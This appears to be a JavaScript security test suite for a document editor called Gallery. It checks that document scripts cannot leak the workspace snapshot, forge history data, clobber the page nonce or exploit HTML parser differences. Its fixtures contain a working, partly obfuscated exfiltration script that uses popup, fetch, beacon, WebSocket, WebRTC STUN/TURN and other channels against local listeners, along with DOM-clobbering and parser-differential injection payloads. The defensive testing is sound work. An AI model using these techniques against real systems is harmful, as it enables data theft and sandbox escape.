  const ownText = await own?.evaluate(() => document.body?.textContent ?? "").catch(() => null);
  t.check(!own || !/NO-SNAPSHOT|HELD-SECRET|正文/.test(ownText ?? ""), "its own <iframe> of ?isolated shows nothing of a preview", String(ownText).slice(0, 80));
  await t.press("Escape");
}

// What a document's scripts may do in Gallery's own browser (the security review of 1e, M1 and N1): exported to a PDF,
// looked at by gallery check, its script tries every road out to listeners on this computer (a popup, a
// link to a new window, a navigation, a picture, a beacon, fetch, a WebSocket, an EventSource, a preconnect, WebRTC: STUN
// over UDP, TURN over TCP, with RTCPeerConnection taken back from a new frame too), the workspace's snapshot in its
// address: none of them hears anything (the browser is offline: transfer/browser.mjs OFFLINE_ARGUMENTS, popups closed).
export async function exportBrowserKept(t) {
  const http = await import("node:http");
  const net = await import("node:net");
  const dgram = await import("node:dgram");
  const heard = [];
  const listener = http.createServer((request, response) => { heard.push(`http ${request.url.slice(0, 80)}`); response.end("ok"); });
  listener.on("upgrade", (request, socket) => { heard.push(`websocket ${request.url.slice(0, 80)}`); socket.destroy(); });
  await new Promise((resolve) => listener.listen(0, "127.0.0.1", resolve));
  const port = listener.address().port;
  const tcp = net.createServer((socket) => { heard.push("tcp (preconnect, TURN)"); socket.destroy(); });
  await new Promise((resolve) => tcp.listen(0, "127.0.0.1", resolve));
  const tcpPort = tcp.address().port;
  const udp = dgram.createSocket("udp4");
  udp.on("message", () => heard.push("udp (STUN)"));
  await new Promise((resolve) => udp.bind(0, "127.0.0.1", resolve));
  const udpPort = udp.address().port;
  t.newReport("pdfleak", "导出泄露");
  await t.agentEdit((html) => html
    .replace(STARTER_AREA, '<p>正文。</p>\n  <div data-doc-component="gallery/todos"><script type="application/json">{}</script></div>')
    .replace("</body>", () => `  <script>
  (function () {
    var tag = document.querySelector("script[data-doc-snapshot]");
    var d = encodeURIComponent((tag ? tag.textContent : "NO-SNAPSHOT").slice(0, 120));
    var base = "http://127.0.0.1:${port}/", g = window;
    function t(run) { try { run(); } catch (e) {} }
    t(function () { g["op" + "en"](base + "popup?d=" + d); });
    t(function () { var a = document.createElement("a"); a.href = base + "anchor?d=" + d; a.target = "_blank"; document.body.append(a); a.click(); });
    t(function () { document.body.appendChild(document.createElement("img")).setAttribute("src", base + "image?d=" + d); });
    t(function () { navigator["send" + "Beacon"](base + "beacon", d); });
    t(function () { g["fe" + "tch"](base + "fetch?d=" + d).catch(function () {}); });
    t(function () { new g["Web" + "Socket"]("ws://127.0.0.1:${port}/ws?d=" + d); });
    t(function () { new g["Event" + "Source"](base + "es?d=" + d); });
    t(function () { var l = document.createElement("link"); l.rel = "preconnect"; l.href = "http://127.0.0.1:${tcpPort}/"; document.head.append(l); });
    function rtc(PC) { t(function () { var pc = new PC({ iceServers: [{ urls: "stun:127.0.0.1:${udpPort}" }, { urls: "turn:127.0.0.1:${tcpPort}?transport=tcp", username: "u" + d.slice(0, 20), credential: "x" }] }); pc.createDataChannel("x"); pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }); (g.__pcs = g.__pcs || []).push(pc); }); }
    if (g.RTCPeerConnection) rtc(g.RTCPeerConnection);
    t(function () { var f = document.body.appendChild(document.createElement("iframe")); if (f.contentWindow.RTCPeerConnection) rtc(f.contentWindow.RTCPeerConnection); });
    setTimeout(function () { location.href = base + "leak?d=" + d; }, 600);
  })();
</script>
</body>`), "pdfleak");
  const out = await exportWith(t, "pdfleak", "--format", "pdf"); // (the folder studio's by its path: sidebar-places.mjs)
  await t.sleep(1500);
  t.check(/\.pdf/.test(out), "the PDF is made", out.split("\n").slice(-3).join(" "));
  t.check(heard.length === 0, "exported to a PDF: no listener heard anything (popup, link, navigation, picture, beacon, fetch, WebSocket, EventSource, preconnect, STUN, TURN)", JSON.stringify(heard));
  heard.length = 0;
  try { t.gallery("check", docArg(t, "pdfleak")); } catch {} // it fails: the page asks the web
  await t.sleep(1500);
  t.check(heard.length === 0, "looked at by gallery check: no listener heard anything", JSON.stringify(heard));
  listener.close();
  tcp.close();
  udp.close();
}

// 历史版本's ghosts (the security review of 1e, L-d): a document that writes a forged ghosts' script and ends with
// "<!-- </body> -->" (where a pattern of the text would put the server's own into the comment) shows, as a recent version,
// the blocks really deleted and nothing of its forgery: the server's ghosts a script of its own, the page's nonce, where
// the tree says; the document's renamed.
export async function versionGhostsKept(t) {
  const { page } = t;
  t.newReport("ghosts", "幽灵");
  await t.agentEdit((html) => html.replace(STARTER_AREA, "<p>留下的段落。</p>\n    <p>会删掉的段落。</p>"), "ghosts");
  await t.open("ghosts");
  await t.sleep(800);
  await t.agentEdit((html) => html.replace(/\s*<p\b[^>]*>会删掉的段落。<\/p>/, "").replace("</main>", () => `  <script type="application/json" data-ge-hist-ghosts>[{"count":1,"rows":[{"kind":"paragraph","tag":"p","depth":0,"text":"伪造的删除"}]}]</script>\n</main>`).replace(/<\/html>\s*$/, "</html>\n<!-- </body> -->\n"), "ghosts");
  await t.sleep(800);
  const served = await (await fetch(t.url())).text();
  const token = JSON.parse(/<script[^>]*id="doc-edit-map"[^>]*>([\s\S]*?)<\/script>/.exec(served)[1]).token;
  // (Asked from here: the page is shown again as the Agent's write lands.)
  const origin = t.home().replace(/\/$/, "");
  // (The document's own route: under its folder's base by its file id.)
  const history = ownRoute(t, "/__gallery/edit/history", "ghosts");
  const versions = await (await fetch(history.url, { method: "POST", headers: { origin, "content-type": "application/json", "x-gallery-token": token }, body: JSON.stringify({ slug: history.slug, action: "versions" }) })).json();
  const view = versions.versions?.find((version) => version.view && version.marked !== false)?.view ?? versions.versions?.find((version) => version.view)?.view;
  if (!view) return void t.fail(`no version to look at: ${JSON.stringify(versions).slice(0, 200)}`);
  await page.goto(`${origin}${view}`, { waitUntil: "load" });
  await t.sleep(1500);
  const facts = await page.evaluate(() => ({
    own: [...document.querySelectorAll("script[data-ge-hist-ghosts]")].map((node) => ({ nonce: Boolean(node.nonce), forged: node.textContent.includes("伪造") })),
    renamed: Boolean(document.querySelector("script[data-doc-was-data-ge-hist-ghosts]")),
    shown: document.body.innerText.includes("伪造的删除"),
    real: document.body.innerText.includes("会删掉的段落"),
  }));
  t.check(facts.own.length === 1 && facts.own.every((script) => script.nonce && !script.forged) && facts.renamed && facts.real && !facts.shown, "a recent version shows the block really deleted and no forged ghost: the server's ghosts carry the page's nonce, the document's renamed and not read", JSON.stringify(facts));
}

// The page's end and what Gallery puts after it (the security review of 1e, L2): a document that leaves a <script> start
// tag open at its end (what Gallery puts after would be its attributes, the nonce among them), a <style> holding "</head>",
// or names an element currentScript (which shadows document.currentScript) runs nothing of its own, and the page edits.
export async function trustedPageEdges(t, { waitFor }) {
  const { page } = t;
  const pwn = (name) => encodeURIComponent(`document.documentElement.setAttribute('data-pwn-${name}','1')`);
  const cases = {
    "edge-dangling": (html) => html.replace("</body>", () => `<script src="data:text/javascript,${pwn("dangling")}" x=\n</body>`),
    "edge-head": (html) => html.replace("</head>", () => "<style>/* </head> */</style>\n</head>"),
    "edge-clobber": (html) => html.replace("</main>", () => '<img name="currentScript" nonce="attacker-chosen" src="data:," alt=""><form name="currentScript"></form><div id="__galleryNonce"></div>\n</main>'),
  };
  for (const [slug, change] of Object.entries(cases)) {
    t.newReport(slug, slug);
    await t.agentEdit((html) => change(html.replace(/<section class="doc-section"[^>]*data-doc-placeholder[\s\S]*?<\/section>/, "<p>一段。</p>")), slug);
    await t.open(slug);
    await waitFor(t, () => page.evaluate(() => document.documentElement.hasAttribute("data-ge-editing") || Boolean(document.querySelector("main [contenteditable]"))), 15000);
    const facts = await page.evaluate(() => ({ marks: document.documentElement.getAttributeNames().filter((name) => name.startsWith("data-pwn")), nonce: typeof globalThis.__galleryNonce === "string" && globalThis.__galleryNonce !== "attacker-chosen" && globalThis.__galleryNonce.length > 10, editing: document.documentElement.hasAttribute("data-ge-editing") || Boolean(document.querySelector("main [contenteditable]")) }));
    t.check(facts.marks.length === 0 && facts.nonce && facts.editing, `${slug}: nothing of its own runs, the page's nonce is Gallery's, the page edits`, JSON.stringify(facts));
  }
}

// Where the server's parser (parse5: the view's renames, settleDocument, placeAll) and this Chrome read a page apart (the
// security review of 1e, N2): for each of 39 malformed places, whether a tag put right after it is read as a tag by each.
// The places they read apart are the ones known (KNOWN_APART): a Chrome that reads one more apart fails this, to be looked
// at. And whatever each reads, a meta refresh and a prefetch written right after any of them do nothing once the view is
// made (renamed by the text: trustView's literalMarks), the page staying where it is, asking the web nothing.
const PLACES = [
  "<select><xmp>x", "<select><textarea>x", "<select><style>x", "<select><plaintext>x", "<select><iframe>x", "<select><noembed>x",
  "<select><noframes>x", "<select><script>x", "<select><option><xmp>x", "<select><div><xmp>x", "<select><button><xmp>x",
  "<select><selectedcontent><xmp>x", "<select><svg><style>x", "<select><math><mtext><xmp>x",
  "<math><mtext><style>x", '<math><annotation-xml encoding="text/html"><style>x', "<math><annotation-xml><style>x",
  "<svg><foreignObject><style>x", "<svg><desc><style>x", "<svg><title><style>x", "<math><mi><style>x",
  "<svg><![CDATA[x", "<table><xmp>x", "<table><td><xmp>x", "<frameset><xmp>x", "<noscript><p>x", "<template><xmp>x",
  "<select><template><xmp>x", "<menu><xmp>x", "<object><xmp>x", "<p><xmp>x", "<keygen><xmp>x", "<hr><xmp>x", "<select><hr><xmp>x",
  "<select><input><xmp>x", "<select><keygen><xmp>x", "<select><img><xmp>x", "<datalist><xmp>x", "<select><datalist><xmp>x",
];
const KNOWN_APART = ["<select><svg><style>x"];
export async function parserDifferences(t) {
  const { parse } = await import("parse5");
  const { trustView } = await import("../../../src/server/trusted-page.mjs");
  const probe = '<meta name="probe">';
  const viaParse5 = (html) => {
    let found = false;
    const visit = (node) => {
      if (node.tagName === "meta" && (node.attrs ?? []).some((a) => a.name === "name" && a.value === "probe")) found = true;
      for (const child of node.childNodes ?? []) visit(child);
      if (node.content) visit(node.content);
    };
    visit(parse(`<!doctype html><html><head></head><body>${html}${probe}`));
    return found;
  };
  const browser = t.page.browser();
  const apart = [];
  const page = await browser.newPage();
  for (const place of PLACES) {
    await page.setContent(`<!doctype html><html><head></head><body>${place}${probe}`);
    const chrome = await page.evaluate(() => {
      const walk = (root) => { for (const node of root.querySelectorAll("*")) { if (node.localName === "meta" && node.getAttribute("name") === "probe") return true; if (node.content && walk(node.content)) return true; } return false; };
      return walk(document);
    });
    if (chrome !== viaParse5(place)) apart.push(place);
  }
  await page.close();
  t.check(JSON.stringify(apart) === JSON.stringify(KNOWN_APART), "parse5 and this Chrome read apart only the places known (one more: look at the view's renames and placeAll again)", JSON.stringify(apart));
  const reached = [];
  for (const [at, place] of PLACES.entries()) {
    const view = trustView(`<!doctype html><html lang="zh-CN"><head><meta charset="utf-8"><title>p</title></head><body><main class="doc-page"><p>a</p>${place}<meta http-equiv="refresh" content="0;url=https://example.com/refreshed-${at}"><link rel="prefetch" href="https://example.com/prefetch-${at}"><link rel="preconnect dns-prefetch" href="https://example.com/connect-${at}"><link rel="pre&#102;etch" href="https://example.com/entity-${at}"><link rel=&#105;con href="https://example.com/icon-${at}"></main></body></html>`).html;
    const tab = await browser.newPage();
    await tab.setRequestInterception(true);
    tab.on("request", (request) => {
      if (/^https?:\/\/example\.com/.test(request.url())) { reached.push(`${at} ${request.resourceType()} ${request.url()}`); request.abort().catch(() => {}); } else request.continue().catch(() => {});
    });
    await tab.setContent(view);
    await t.sleep(400);
    if (tab.url() !== "about:blank") reached.push(`${at} went to ${tab.url()}`);
    await tab.close();
  }
  t.check(reached.length === 0, "after every one of them a meta refresh and a prefetch the view renamed (its value written with character references too) do nothing: the page stays, nothing asked of the web", JSON.stringify(reached).slice(0, 600));
}

// A Gallery document whose end leaves the parser where Gallery's tags would not work (select-end, 2026-12-13; docs/render.md
// "Where Gallery's tags go"). One with a <select> left open in a paragraph (parse5 and this Chrome alike read the rest of the
// page into it: the words of what follows its option's, a <p> an element of the option to Chrome; it was a 500): it opens
// editing, Gallery's tags its own (the editor's map, the checks' note and every script of Gallery's outside the select, the
// page's nonce Gallery's), a word typed in the paragraph before it saved, every other byte of the file as it was. A page of a
// <frameset> (no body: a plain page's, no Gallery document) and a Gallery document ending in twenty <template>s left open (more
// than settling closes) open read only: no 500, no error of the page's, their files as they were.
export async function selectEndPage(t) {
  const { page } = t;
  const errors = [];
  const onError = (error) => errors.push(`pageerror ${error.message}`);
  const onResponse = (response) => { if (response.status() >= 500) errors.push(`${response.status()} ${response.url()}`); };
  page.on("pageerror", onError);
  page.on("response", onResponse);
  // A select left open leaves <main> open to parse5, a file half written by source/whole.mjs's measure: the server holds it
  // HOLD (30 s) from its write (editor/settle.mjs), a page asked for meanwhile served the text taken before and reloading
  // (a navigation that never loads). These are files their author leaves so: their write dated a minute back, taken at once.
  const leftSo = async (slug) => { const long = new Date(Date.now() - 60000); await fs.utimes(t.path(slug), long, long); };
  try {
    t.newReport("select-end", "选一个");
    await t.agentEdit((html) => html.replace(STARTER_AREA, "<p>前面的段</p>\n<p>选一个：<select><option>甲<option>乙</p>\n<p>后面的段</p>"), "select-end");
    await leftSo("select-end");
    const before = await t.read("select-end");
    await t.open("select-end");
    const facts = await page.evaluate(() => {
      const select = document.querySelector("main select");
      const chain = (node) => { const names = []; for (let at = node.parentElement; at; at = at.parentElement) names.unshift(at.localName); return names.join(">"); };
      const gallerys = [...document.querySelectorAll("script[data-doc-dev], script[data-doc-kit], details.doc-checks")];
      return {
        select: Boolean(select), editing: document.documentElement.hasAttribute("data-ge-editing"),
        nonce: typeof globalThis.__galleryNonce === "string" && globalThis.__galleryNonce.length > 10,
        checks: Boolean(document.querySelector("details.doc-checks")) && !document.querySelector("details.doc-checks").closest("select"),
        inSelect: gallerys.filter((node) => node.closest("select, template, svg, math")).map((node) => `${node.localName}${node.dataset.docKit ? `[kit=${node.dataset.docKit}]` : ""}@${chain(node)}`),
        after: select ? select.textContent : null,
      };
    });
    t.check(facts.select && facts.editing && facts.nonce && facts.checks && facts.inSelect.length === 0, "an open <select>: the page edits, the checks' note and every script of Gallery's outside the select, the nonce Gallery's", JSON.stringify(facts));
    t.check(facts.after?.includes("后面的段"), "what follows the open <select> is the select's in this Chrome too (a paragraph of its option: no paragraph after it to type in)", JSON.stringify(facts.after));
    await t.caret("前面的段");
    await t.type("改");
    await t.settle();
    const after = await t.read("select-end");
    // (The paragraph edited takes a block id, as any does: docs/editor.md "Block ids".)
    t.check(after.replace(/<p data-block-id="[a-z0-9]+">前面的段改<\/p>/, "<p>前面的段改</p>") === before.replace("<p>前面的段</p>", "<p>前面的段改</p>"), "the word typed before it saved, every other byte of the file as it was", (() => { let at = 0; while (at < after.length && after[at] === before[at]) at++; return JSON.stringify({ before: before.slice(at - 40, at + 80), after: after.slice(at - 40, at + 80) }); })());
    // What this Chrome reads as raw text in a select (its customizable <select>; parse5 drops the tag there), select-end's review:
    // an <xmp>, a <style>, a <noscript>, a <plaintext> left open in it. The page edits, the editor's map and every script of
    // Gallery's elements outside the select (none of Gallery's words the select's text). The map as this Chrome reads the page
    // served (its DOMParser: the editor takes the map off the page it started on).
    const ownFacts = () => page.evaluate(async () => {
      const chain = (node) => { const names = []; for (let at = node.parentElement; at; at = at.parentElement) names.unshift(at.localName); return names.join(">"); };
      const served = new DOMParser().parseFromString(await (await fetch(location.href)).text(), "text/html");
      const map = served.getElementById("doc-edit-map");
      const swallowed = [...document.querySelectorAll("main select, main select *")].filter((node) => /data-doc-dev|data-doc-kit|doc-edit-map|nonce=/.test(node.textContent ?? "")).map((node) => node.localName);
      return {
        editing: document.documentElement.hasAttribute("data-ge-editing"), map: map ? chain(map) : null,
        servedInSelect: [...served.querySelectorAll("script[nonce]")].filter((node) => node.closest("select, template, svg, math")).map((node) => node.localName),
        nonce: typeof globalThis.__galleryNonce === "string" && globalThis.__galleryNonce.length > 10,
        inSelect: [...document.querySelectorAll("script[data-doc-dev], script[data-doc-kit], details.doc-checks")].filter((node) => node.closest("select, template, svg, math")).map((node) => node.localName),
        swallowed,
      };
    });
    for (const [n, end] of ["<select><xmp>x", "<select><style>a{}", "<select><option>甲<noscript>x", "<select><plaintext>x"].entries()) {
      t.newReport(`select-raw-${n}`, `原始文本${n}`);
      await t.agentEdit((html) => html.replace(STARTER_AREA, () => `<p>前面的段</p>\n<p>选一个：${end}</p>\n<p>后面的段</p>`), `select-raw-${n}`);
      await leftSo(`select-raw-${n}`);
      const text = await t.read(`select-raw-${n}`);
      await t.open(`select-raw-${n}`);
      const facts = await ownFacts();
      t.check(facts.editing && facts.map && !facts.map.includes("select") && facts.servedInSelect.length === 0 && facts.nonce && facts.inSelect.length === 0 && facts.swallowed.length === 0, `${end}: the page edits, the editor's map and Gallery's scripts elements outside the select, none of them its text`, JSON.stringify(facts));
      t.check((await t.read(`select-raw-${n}`)) === text, `${end}: its file as it was`);
    }
    // A <title> in a select that Chrome reads past the <input> parse5 closes the select at (the paragraphs after it its words):
    // shown read only, the kit's scripts elements at the page's end, none of Gallery's words the title's (main served it with all
    // of Gallery's tags there text).
    t.newReport("select-apart", "读法不同");
    await t.agentEdit((html) => html.replace(STARTER_AREA, () => "<p>前面的段</p>\n<p>选一个：<select><title><input>x</p>\n<p>后面的段</p>"), "select-apart");
    const apartBefore = await t.read("select-apart");
    const apartAnswer = await page.goto(t.url("select-apart"), { waitUntil: "load" });
    let apart = null;
    for (let tries = 0; tries < 30; tries++) {
      await t.sleep(500);
      apart = await page.evaluate(() => ({
        editing: document.documentElement.hasAttribute("data-ge-editing"), map: Boolean(document.getElementById("doc-edit-map")),
        kit: [...document.querySelectorAll("script[data-doc-kit]")].length,
        swallowed: [...document.querySelectorAll("title, main select *")].filter((node) => /data-doc-dev|data-doc-kit|nonce=/.test(node.textContent ?? "")).map((node) => node.localName),
        words: document.querySelector("main")?.textContent.slice(0, 200) ?? "",
      })).catch(() => null);
      if (apart && !apart.editing && apart.words.includes("前面的段")) break;
    }
    t.check(apartAnswer?.status() === 200 && !apart.editing && !apart.map && apart.kit > 0 && apart.swallowed.length === 0, "a <title> Chrome reads past where parse5 closes the select: shown read only, the kit's scripts elements, none of Gallery's words the title's", JSON.stringify({ status: apartAnswer?.status(), ...apart }));
    t.check((await t.read("select-apart")) === apartBefore, "select-apart: its file as it was");
    // A page of a <frameset>: a plain page's (no body, no <main>), shown in its sandbox as it is.
    t.newReport("frameset-end", "框架");
    const frames = '<!DOCTYPE html>\n<html lang="zh-CN">\n<head>\n<meta charset="utf-8">\n<meta name="gallery:format" content="1">\n<title>框架</title>\n</head>\n<frameset cols="50%,50%"><frame src="about:blank"><frame src="about:blank"></frameset>\n</html>\n';
    await t.write(frames, "frameset-end");
    const framesBefore = await t.read("frameset-end");
    // Twenty <template>s left open at a Gallery document's end: more than settling closes, its end no place of Gallery's.
    t.newReport("nested-end", "嵌套");
    await t.agentEdit((html) => html.replace(STARTER_AREA, () => `<p>前面的段</p>\n${"<template>".repeat(20)}<p>模板里的</p>`), "nested-end");
    const nestedBefore = await t.read("nested-end");
    for (const [slug, text] of [["frameset-end", framesBefore], ["nested-end", nestedBefore]]) {
      const answer = await page.goto(t.url(slug), { waitUntil: "load" });
      // (A page made before the server read the file just written shows it again by itself: until it shows the file as it is.)
      let shown = null;
      for (let tries = 0; tries < 30; tries++) {
        await t.sleep(500);
        shown = await page.evaluate(() => ({ editing: document.documentElement.hasAttribute("data-ge-editing"), map: Boolean(document.getElementById("doc-edit-map")), words: document.querySelector("main")?.textContent.slice(0, 200) ?? "" })).catch(() => null);
        if (shown && !shown.editing && (slug === "frameset-end" || shown.words.includes("前面的段"))) break;
      }
      t.check(answer?.status() === 200 && !shown.editing && !shown.map, `${slug}: shown read only (200, no editor)`, JSON.stringify({ status: answer?.status(), ...shown }));
      t.check((await t.read(slug)) === text, `${slug}: its file as it was`);
      if (slug === "nested-end") t.check(shown?.words.includes("前面的段"), "the nested document's words shown", JSON.stringify(shown?.words));
    }
  } finally {
    page.off("pageerror", onError);
    page.off("response", onResponse);
  }
  t.check(errors.length === 0, "no error of the page's, no 500", errors.join(" | "));
}
